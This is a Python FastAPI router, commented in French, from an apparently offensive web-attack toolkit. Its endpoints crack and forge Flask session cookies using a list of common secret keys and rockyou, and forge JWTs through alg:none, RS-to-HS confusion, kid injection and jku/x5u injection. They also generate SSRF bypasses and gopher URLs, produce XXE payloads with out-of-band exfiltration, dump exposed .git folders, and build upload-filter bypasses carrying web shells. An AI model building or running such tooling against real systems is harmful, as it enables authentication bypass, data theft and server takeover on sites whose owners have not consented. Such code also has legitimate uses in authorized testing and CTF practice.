"""Endpoints web supplémentaires (cookies de session Flask...).

Fichier séparé du gros routeur web_attack pour limiter les conflits en
travail parallèle. Même préfixe `/api/web`, enregistré à côté dans main.py.
"""
from __future__ import annotations

import json
import re
from pathlib import Path
from urllib.parse import urlparse

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel

from .. import git_dumper, web_jwt, web_recon, web_ssrf_xxe, web_tokens, web_upload
from ..config import DOWNLOADS_DIR, find_rockyou

router = APIRouter(prefix="/api/web", tags=["web"])

# Clés secrètes Flask qui traînent partout (tutoriels, exemples, défauts) --
# testées en premier, avant la grosse wordlist.
_COMMON_FLASK_KEYS = [
    "secret", "secret_key", "SECRET_KEY", "change-me", "changeme", "CHANGEME",
    "your-secret-key", "your_secret_key", "my-secret-key", "dev", "development",
    "flask", "password", "123456", "admin", "test", "supersecret", "super-secret",
    "key", "s3cr3t", "secretkey", "please-change-me", "CHANGE_ME", "not-so-secret",
    "this-is-secret", "default", "insecure", "qwerty", "letmein", "ctf", "flag",
]


class CookieBody(BaseModel):
    cookie: str


@router.post("/flask/decode")
def flask_decode(body: CookieBody):
    """Lit le contenu d'un cookie de session Flask (il n'est pas chiffré)."""
    try:
        return web_tokens.decode_payload(body.cookie)
    except Exception as e:  # noqa: BLE001
        raise HTTPException(400, f"décodage impossible : {e}")


class FlaskCrackBody(BaseModel):
    cookie: str
    wordlist: str | None = None   # chemin absolu, sinon rockyou si trouvé
    max_words: int = 2_000_000


@router.post("/flask/crack")
def flask_crack(body: FlaskCrackBody):
    """Retrouve la clé secrète : clés Flask courantes d'abord, puis la
    wordlist fournie (ou rockyou si disponible)."""
    words = list(_COMMON_FLASK_KEYS)
    wl = body.wordlist or find_rockyou()
    if wl:
        try:
            with open(wl, encoding="utf-8", errors="ignore") as f:
                for i, line in enumerate(f):
                    if i >= body.max_words:
                        break
                    w = line.rstrip("\r\n")
                    if w:
                        words.append(w)
        except OSError as e:
            raise HTTPException(400, f"wordlist illisible : {e}")
    r = web_tokens.crack(body.cookie, words)
    r["wordlist_utilisée"] = wl or "(clés courantes seulement -- aucune rockyou trouvée)"
    return r


class FlaskForgeBody(BaseModel):
    payload: str   # JSON (objet) du contenu de session voulu
    secret: str


@router.post("/flask/forge")
def flask_forge(body: FlaskForgeBody):
    """Fabrique un cookie de session Flask signé avec la clé donnée."""
    try:
        payload = json.loads(body.payload)
    except json.JSONDecodeError as e:
        raise HTTPException(400, f"payload JSON invalide : {e}")
    cookie = web_tokens.sign(payload, body.secret)
    return {"cookie": cookie,
            "verdict": "Mets cette valeur dans le cookie « session » de ton navigateur (ou -b "
                       "\"session=...\" avec curl)."}


class JwtConfusionBody(BaseModel):
    payload: dict
    public_key: str


@router.post("/jwt/confusion-rs-hs")
def jwt_confusion(body: JwtConfusionBody):
    """RS256 -> HS256 : signe un JWT en HS256 avec la clé publique RSA."""
    return web_tokens.jwt_confusion_rs_to_hs(body.payload, body.public_key)


class JwtForgeHs256Body(BaseModel):
    payload: dict
    secret: str = ""
    kid: str | None = None


@router.post("/jwt/forge-hs256")
def jwt_forge_hs256(body: JwtForgeHs256Body):
    """Signe un JWT en HS256 avec une clé choisie + un kid injecté
    (ex: kid pointant vers un fichier au contenu connu, ou /dev/null -> clé
    vide)."""
    extra = {"kid": body.kid} if body.kid else None
    token = web_tokens.jwt_sign_hs256(body.payload, body.secret.encode(), extra)
    return {"token": token,
            "verdict": "Si le serveur résout le kid vers une valeur que tu connais (fichier au "
                       "contenu prévisible, /dev/null = clé vide, ou injection renvoyant une valeur "
                       "choisie), signe avec cette valeur et il acceptera le token."}


class JsReconBody(BaseModel):
    url: str
    via_caido: bool = False


@router.post("/js-recon")
async def js_recon(body: JsReconBody):
    """Récupère la page et ses scripts, en extrait endpoints et secrets."""
    return await web_recon.recon(body.url, body.via_caido)


# ── SSRF ───────────────────────────────────────────────────────────────────
class SsrfBody(BaseModel):
    target_url: str
    expected_host: str = ""


@router.post("/ssrf/bypasses")
def ssrf_bypasses(body: SsrfBody):
    """Variantes d'URL pour contourner un filtre SSRF visant localhost
    (encodages d'IP, astuces @/#, notes DNS rebinding / cloud metadata)."""
    return web_ssrf_xxe.ssrf_bypasses(body.target_url, body.expected_host)


class SsrfGopherBody(BaseModel):
    raw_request: str
    host: str = "127.0.0.1"
    port: int = 6379
    scheme_target: str = "http"


@router.post("/ssrf/gopher")
def ssrf_gopher(body: SsrfGopherBody):
    """Fabrique une URL gopher:// depuis une requête brute, pour parler à un
    service interne (Redis, HTTP interne…) en TCP."""
    return web_ssrf_xxe.ssrf_gopher(body.raw_request, body.host, body.port,
                                    body.scheme_target)


# ── XXE ──────────────────────────────────────────────────────────────────
class XxeBody(BaseModel):
    target_file: str = "/etc/passwd"
    collab_url: str = ""
    root_tag: str = "data"


@router.post("/xxe/payloads")
def xxe_payloads(body: XxeBody):
    """Génère les payloads XXE classiques (lecture de fichier, wrapper PHP,
    SSRF, exfiltration OOB via DTD externe, erreur-based)."""
    return web_ssrf_xxe.xxe_payloads(body.target_file, body.collab_url, body.root_tag)


# ── Dumper de .git exposé ──────────────────────────────────────────────────
class GitDumpBody(BaseModel):
    url: str
    out_dir: str | None = None   # défaut : sous le dossier de téléchargements
    via_caido: bool = False


@router.post("/git-dump")
async def git_dump(body: GitDumpBody):
    """Télécharge un .git exposé et reconstruit les fichiers source."""
    out = body.out_dir
    if not out:
        host = urlparse(body.url if "://" in body.url else "http://" + body.url).hostname or "cible"
        safe = re.sub(r"[^A-Za-z0-9_.-]", "_", host)
        out = str(Path(DOWNLOADS_DIR) / f"gitdump-{safe}")
    try:
        return await git_dumper.dump(body.url, out, body.via_caido)
    except Exception as e:  # noqa: BLE001
        raise HTTPException(400, f"dump impossible : {e}")


# ── JWT avancé (alg:none, kid, jku/x5u) ────────────────────────────────────
class JwtDecodeBody(BaseModel):
    token: str


@router.post("/jwt/decode")
def jwt_decode(body: JwtDecodeBody):
    """Décode l'en-tête et le payload d'un JWT (sans vérifier la signature)."""
    return web_jwt.decode(body.token)


class JwtPayloadBody(BaseModel):
    payload: dict


@router.post("/jwt/alg-none")
def jwt_alg_none(body: JwtPayloadBody):
    """Forge des tokens « alg: none » (plusieurs casses) pour le payload donné."""
    return web_jwt.alg_none(body.payload)


@router.post("/jwt/kid-inject")
def jwt_kid_inject(body: JwtPayloadBody):
    """Génère les tokens pour les abus du champ kid (path traversal, SQLi)."""
    return web_jwt.kid_inject(body.payload)


class JwtJkuBody(BaseModel):
    payload: dict
    attacker_jwks_url: str
    header_field: str = "jku"   # jku ou x5u


@router.post("/jwt/jku-inject")
def jwt_jku_inject(body: JwtJkuBody):
    """Génère une clé RSA, le JWKS à héberger et un token RS256 dont l'en-tête
    jku/x5u pointe vers ton JWKS."""
    if body.header_field not in ("jku", "x5u"):
        raise HTTPException(400, "header_field doit être « jku » ou « x5u ».")
    return web_jwt.jku_inject(body.payload, body.attacker_jwks_url, body.header_field)


# ── Contournement d'upload ─────────────────────────────────────────────────
class UploadBypassBody(BaseModel):
    lang: str = "php"            # php, php-short, jsp, asp, aspx
    base_name: str = "shell"
    real_ext: str = "jpg"        # extension image autorisée (gif/png/jpg...)
    payload: str | None = None   # contenu du shell (sinon shell par défaut)
    cmd_param: str | None = None


@router.post("/upload-bypass")
def upload_bypass(body: UploadBypassBody):
    """Génère les variantes classiques pour passer un filtre d'upload
    (doubles extensions, extensions alternatives, octet nul, polyglotte image,
    .htaccess, SVG piégé)."""
    return web_upload.upload_bypasses(body.lang, body.base_name, body.real_ext,
                                      body.payload, body.cmd_param)
